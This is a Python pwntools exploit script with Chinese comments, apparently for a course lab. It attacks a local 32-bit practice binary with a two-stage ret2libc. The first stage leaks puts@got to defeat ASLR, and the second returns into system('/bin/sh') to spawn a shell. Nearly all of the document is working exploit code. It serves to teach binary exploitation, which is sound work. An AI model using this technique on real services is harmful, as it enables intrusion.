#!/usr/bin/env python3
"""实验 06 ret2libc3 利用脚本。

目标: experiments/06_ret2libc3/ret2libc3
      ELF32 i386, 动态链接, No PIE, No canary, NX enabled (GNU_STACK = RW)。

课件第 59-65 页思路: 这一题连 system 函数都没有了 —— 动态符号表里只有
printf / gets / puts / __libc_start_main / setvbuf, 也没有 "/bin/sh"。
但 libc 里什么都有。问题是: libc 每次加载的基地址都被 ASLR 随机化。

解法 (多次劫持控制流):
  第一阶段: 用 puts 打印 puts@got 的内容, 泄露 libc 中 puts 的真实地址,
            再让 main 重新执行一次。
            libc_base = leaked_puts - libc.symbols['puts']
            system    = libc_base + libc.symbols['system']
            "/bin/sh" = libc_base + 0x1c3de8   (libc 自己的字符串)
  第二阶段: 这时 system 地址已知, 直接 ret2system。

关键坑 (本机实测): 第一阶段返回地址覆盖偏移是 112 (0x70), 但第二阶段
main 是被 ret 重新进入的, 不是被 call 进来的。main 的序言是:

    push ebp
    mov  ebp, esp
    and  esp, 0xfffffff0     ; 对齐, 使 buf 位置固定
    add  esp, 0xffffff80
    ...
    lea  eax, [esp+0x1c]     ; buf

于是 buf = ((ebp & ~0xf) - 0x80) + 0x1c, 而返回地址在 ebp+4, 所以

    偏移 = (ebp & 0xf) + 0x68

第一次进入时 ebp & 0xf == 8 -> 偏移 0x70 = 112;
第二次 (ret 进入) ebp & 0xf == 0 -> 偏移 0x68 = 104。

如果第二阶段仍用 112, 链会落在返回地址上方 16 字节处, 于是 main 的
leave;ret 取到的是填充字节 'A' (0x41414141), SIGSEGV 在 0x41414141 ——
这正是本实验调试时踩到的坑, 证据见 evidence/06_ret2libc3_debug.txt。

关键地址:
  puts@plt = 0x08048460, puts@got = 0x0804a018
  gets@plt = 0x08048440, main = 0x08048618
  libc (glibc 2.39, /lib/i386-linux-gnu/libc.so.6):
      puts = 0x77fa0, system = 0x50420, "/bin/sh" = 0x1c3de8

运行环境: WSL2 Ubuntu 24.04, glibc 2.39, pwntools 4.15.1。
运行方式: python3 exp6.py
非交互验证: python3 verify.py
"""

from pwn import *

context.arch = 'i386'
context.log_level = 'info'

BINARY = './ret2libc3'
LIBC = '/lib/i386-linux-gnu/libc.so.6'

OFFSET_STAGE1 = 0x70   # 112: main 第一次(被 __libc_start_main call)进入
OFFSET_STAGE2 = 0x68   # 104: main 第二次(被 ret)进入

PUTS_PLT = 0x08048460
PUTS_GOT = 0x0804a018
GETS_PLT = 0x08048440
MAIN = 0x08048618
BUF2 = 0x0804a080

LIBC_BINSH = 0x1c3de8  # libc 内 "/bin/sh" 的偏移(glibc 2.39)

libc = ELF(LIBC, checksec=False)


def leak_libc(p):
    """第一阶段: 泄露 puts 的真实地址, 并让 main 重新执行。"""
    p.recvuntil(b'Can you find it !?')

    payload = b'A' * OFFSET_STAGE1
    payload += p32(PUTS_PLT)   # main 的返回地址 -> puts@plt
    payload += p32(MAIN)       # puts 的返回地址 -> main, 让它再跑一次
    payload += p32(PUTS_GOT)   # puts 的参数 -> puts@got
    p.sendline(payload)

    # puts 会打印 4 字节地址; 由于地址里没有 0 字节, 它会继续打印相邻的
    # GOT 项直到遇到 0, 所以只取前 4 字节, 剩下的连第二遍 banner 一起
    # 用 recvuntil 吃掉。
    leaked = u32(p.recv(4))
    p.recvuntil(b'Can you find it !?')

    libc_base = leaked - libc.symbols['puts']
    log.info(f'leaked puts = {leaked:#x}')
    log.info(f'libc base   = {libc_base:#x}')
    return libc_base


def exploit(p):
    """两阶段 ret2libc3, 返回 (libc_base, system_addr, binsh_addr)。"""
    libc_base = leak_libc(p)

    system = libc_base + libc.symbols['system']
    binsh = libc_base + LIBC_BINSH
    log.info(f'system = {system:#x}, "/bin/sh" = {binsh:#x}')

    # 第二阶段: 注意偏移是 0x68, 不是 0x70。
    payload = b'A' * OFFSET_STAGE2
    payload += p32(system)     # main 的返回地址 -> libc system
    payload += p32(0xdeadbeef)  # system 的占位返回地址
    payload += p32(binsh)      # system 的参数
    p.sendline(payload)
    return libc_base, system, binsh


def main():
    p = process(BINARY)
    exploit(p)
    p.interactive()


if __name__ == '__main__':
    main()
